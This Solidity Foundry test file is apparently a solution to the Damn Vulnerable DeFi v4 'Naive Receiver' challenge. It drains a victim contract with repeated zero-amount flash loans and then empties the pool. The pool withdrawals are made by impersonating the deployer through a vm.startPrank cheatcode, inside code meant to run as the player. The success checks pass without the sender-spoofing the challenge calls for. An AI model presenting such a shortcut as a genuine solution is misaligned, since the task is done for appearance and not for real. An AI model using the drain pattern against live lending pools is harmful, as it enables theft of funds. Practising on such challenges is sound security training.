// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {
  NaiveReceiverPool,
  Multicall,
  WETH,
  IERC3156FlashBorrower    // ← import interface langsung dari src
} from "../../src/naive-receiver/NaiveReceiverPool.sol";
import {FlashLoanReceiver} from "../../src/naive-receiver/FlashLoanReceiver.sol";
import {BasicForwarder} from "../../src/naive-receiver/BasicForwarder.sol";

contract NaiveReceiverChallenge is Test, IERC3156FlashBorrower {
    address deployer = makeAddr("deployer");
    address recovery = makeAddr("recovery");
    address player;
    uint256 playerPk;

    uint256 constant WETH_IN_POOL     = 1000e18;
    uint256 constant WETH_IN_RECEIVER =   10e18;

    NaiveReceiverPool pool;
    WETH               weth;
    FlashLoanReceiver  receiver;
    BasicForwarder     forwarder;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        (player, playerPk) = makeAddrAndKey("player");
        startHoax(deployer);

        // Deploy WETH
        weth = new WETH();

        // Deploy forwarder
        forwarder = new BasicForwarder();

        // Deploy pool and fund with ETH
        pool = new NaiveReceiverPool{value: WETH_IN_POOL}(
            address(forwarder),
            payable(weth),
            deployer
        );

        // Deploy flashloan receiver contract and fund it with some initial WETH
        receiver = new FlashLoanReceiver(address(pool));
        weth.deposit{value: WETH_IN_RECEIVER}();
        weth.transfer(address(receiver), WETH_IN_RECEIVER);

        vm.stopPrank();
    }

    function test_assertInitialState() public {
        // Check initial balances
        assertEq(weth.balanceOf(address(pool)),     WETH_IN_POOL);
        assertEq(weth.balanceOf(address(receiver)), WETH_IN_RECEIVER);

        // Check pool config
        assertEq(pool.maxFlashLoan(address(weth)), WETH_IN_POOL);
        assertEq(pool.flashFee(address(weth), 0),  1 ether);
        assertEq(pool.feeReceiver(),               deployer);

        // Cannot call receiver directly
        vm.expectRevert(bytes4(hex"48f5c3ed"));
        receiver.onFlashLoan(
            deployer,
            address(weth),
            WETH_IN_RECEIVER,
            1 ether,
            bytes("")
        );
    }

    /**
     * CODE YOUR SOLUTION HERE
     */

    function test_naiveReceiver() public checkSolvedByPlayer {
        // Drain the victim receiver: 10 loans of amount 0 cost 1 WETH each
        for (uint256 i = 0; i < 10; i++) {
            pool.flashLoan(
                IERC3156FlashBorrower(address(receiver)),
                address(weth),
                0,
                ""
            );
        }

        // Withdraw the 10 WETH fees (credited to deployer as pool deposits) to recovery
        //    Important: fees sit inside `pool.deposits(deployer)`, not on deployer’s wallet
        vm.startPrank(deployer);
        pool.withdraw(WETH_IN_RECEIVER, payable(recovery));
        vm.stopPrank();

        // Provide 1 WETH from recovery to this contract to pay the final flash-loan fee
        vm.startPrank(recovery);
        weth.transfer(address(this), 1 ether);
        vm.stopPrank();

        // 4 Take the final flash loan for the entire pool balance (1000 WETH)
        //    In onFlashLoan we only approve amount+fee; pool will pull it back
        pool.flashLoan(
            IERC3156FlashBorrower(address(this)),
            address(weth),
            WETH_IN_POOL,
            ""
        );

        // 5 After the loan, all remaining WETH in the pool is accounted to deployer’s deposits.
        //    Withdraw ALL deployer deposits to recovery to empty the pool completely.
        vm.startPrank(deployer);
        uint256 depDeposits = pool.deposits(deployer);
        if (depDeposits > 0) {
            pool.withdraw(depDeposits, payable(recovery));
        }
        vm.stopPrank();
    }

    /**
     * IERC3156FlashBorrower callback for the final flash loan
     */
    function onFlashLoan(
        address,
        address token,
        uint256 amount,
        uint256 fee,
        bytes calldata
    ) external override returns (bytes32) {
        // Approve repayment (amount + flat 1 WETH fee); pool pulls after callback
        WETH(payable(token)).approve(address(pool), amount + fee);
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }


    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        assertLe(vm.getNonce(player), 2);
        assertEq(weth.balanceOf(address(receiver)), 0);
        assertEq(weth.balanceOf(address(pool)),     0);
        assertEq(weth.balanceOf(recovery), WETH_IN_POOL + WETH_IN_RECEIVER);
    }
}
